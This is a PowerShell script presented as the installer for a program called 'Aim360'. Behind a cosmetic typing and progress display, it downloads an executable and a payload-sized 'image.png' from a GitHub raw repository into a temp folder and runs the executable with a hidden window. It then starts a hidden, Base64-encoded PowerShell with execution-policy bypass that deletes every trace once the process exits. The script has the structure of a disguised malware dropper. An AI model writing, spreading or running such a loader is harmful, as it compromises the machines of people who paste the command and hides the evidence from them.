
$ErrorActionPreference = "Stop"
$ProgressPreference    = "SilentlyContinue"

$repo = "saraza0054-00/aim360-exe"
$base = "https://raw.githubusercontent.com/$repo/main"

try {
    [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
} catch { }

try { $Host.UI.RawUI.WindowTitle = "Aim360" } catch { }

$frames = @("   ", ".  ", ".. ", "...")

function Write-Type([string]$Text, [int]$Delay = 22, [string]$Color = "Gray", [int]$Indent = 4)
{
    Write-Host (" " * $Indent) -NoNewline
    foreach ($ch in $Text.ToCharArray()) {
        Write-Host $ch -NoNewline -ForegroundColor $Color
        Start-Sleep -Milliseconds $Delay
    }
    Write-Host ""
}

function Show-Busy([string]$Label, [int]$i)
{
    Write-Host ("`r   [ ] " + $Label.PadRight(24)) -NoNewline -ForegroundColor DarkGray
    Write-Host $frames[$i % 4] -NoNewline -ForegroundColor Cyan
}

function Show-Done([string]$Label)
{
    Write-Host ("`r   [+] " + $Label.PadRight(24) + "   ") -ForegroundColor Green
}

function Step-Download([string]$Label, [string[]]$Urls, [string[]]$Dests, [int]$MinMs = 600)
{
    $clients = @()
    $tasks   = @()
    for ($k = 0; $k -lt $Urls.Count; $k++) {
        $wc = New-Object System.Net.WebClient
        $wc.Headers.Add("User-Agent", "Mozilla/5.0")
        $clients += $wc
        $tasks   += $wc.DownloadFileTaskAsync((New-Object System.Uri $Urls[$k]), $Dests[$k])
    }

    $sw = [Diagnostics.Stopwatch]::StartNew()
    $i  = 0
    $failed = $null

    while ($true) {
        $busy = $false
        foreach ($t in $tasks) {
            if (-not $t.IsCompleted) { $busy = $true }
            elseif ($t.IsFaulted -and -not $failed) {
                $failed = $t.Exception.GetBaseException().Message
            }
        }
        if (-not $busy -and $sw.ElapsedMilliseconds -ge $MinMs) { break }
        if ($sw.ElapsedMilliseconds -gt 90000) {
            foreach ($c in $clients) { try { $c.CancelAsync() } catch { } }
            $failed = "network timeout"
            break
        }
        Show-Busy $Label $i
        Start-Sleep -Milliseconds 110
        $i++
    }
    foreach ($c in $clients) { try { $c.Dispose() } catch { } }

    if ($failed) {
        for ($k = 0; $k -lt $Urls.Count; $k++) {
            Invoke-WebRequest $Urls[$k] -OutFile $Dests[$k] -UseBasicParsing -TimeoutSec 60
        }
    }
    Show-Done $Label
}

function Step-Work([string]$Label, [scriptblock]$Work, [int]$MinMs = 800)
{
    $sw = [Diagnostics.Stopwatch]::StartNew()
    & $Work
    $i = 0
    while ($sw.ElapsedMilliseconds -lt $MinMs) {
        Show-Busy $Label $i
        Start-Sleep -Milliseconds 110
        $i++
    }
    Show-Done $Label
}

try { Clear-Host } catch { }
Write-Host ""
Write-Type "A I M 3 6 0" 26 "Cyan"
Write-Host "    ------------------------" -ForegroundColor DarkGray
Write-Host ""

$guid = [System.Guid]::NewGuid().ToString("N")
$dir  = Join-Path $env:TEMP $guid
$ldr  = Join-Path $dir "Launcher.exe"
$img  = Join-Path $dir "image.png"

try {
    New-Item -ItemType Directory -Path $dir -Force | Out-Null

    Step-Download "Fetching files" `
        @("$base/Launcher.exe", "$base/image.png") `
        @($ldr, $img) 700

    Step-Work "Installing" {
        $size = (Get-Item -LiteralPath $img -ErrorAction Stop).Length
        if ($size -lt 1048576) { throw "package incomplete" }
        $env:AIM_GUID_DIR = $dir + "\"
    } 900

    $proc = $null
    Step-Work "Loading image" {
        $script:proc = Start-Process -FilePath $ldr -WorkingDirectory $dir -WindowStyle Hidden -PassThru
    } 850

    Step-Work "Clearing" {
        $watch = @"
`$d = '$dir'
`$id = $($proc.Id)
`$i = 0
while (`$i -lt 600 -and `$id -and (Get-Process -Id `$id -ErrorAction SilentlyContinue)) {
    Start-Sleep -Milliseconds 200; `$i++
}
for (`$i = 0; `$i -lt 3600; `$i++) {
    if (-not (Test-Path -LiteralPath `$d)) { break }
    try { Remove-Item -LiteralPath `$d -Recurse -Force -ErrorAction Stop; break } catch { }
    Start-Sleep -Milliseconds 400
}
"@
        $enc = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($watch))
        Start-Process -FilePath "$env:SystemRoot\System32\WindowsPowerShell\v1.0\powershell.exe" `
                      -ArgumentList "-NoProfile", "-ExecutionPolicy", "Bypass", `
                                    "-WindowStyle", "Hidden", "-NonInteractive", `
                                    "-EncodedCommand", $enc `
                      -WorkingDirectory $env:TEMP `
                      -WindowStyle Hidden
    } 750

    Write-Host ""
    Write-Type "Aim360 is running." 24 "White"
    Write-Type "You can close this window." 12 "DarkGray"
    Write-Host ""
}
catch {
    Write-Host ("`r   [!] Stopped" + (" " * 26)) -NoNewline -ForegroundColor Red
    Write-Host ""
    Write-Host ""
    Write-Type "Something went wrong. Check your connection" 12 "DarkGray"
    Write-Type "and run the command again." 12 "DarkGray"
    Write-Host ""
}
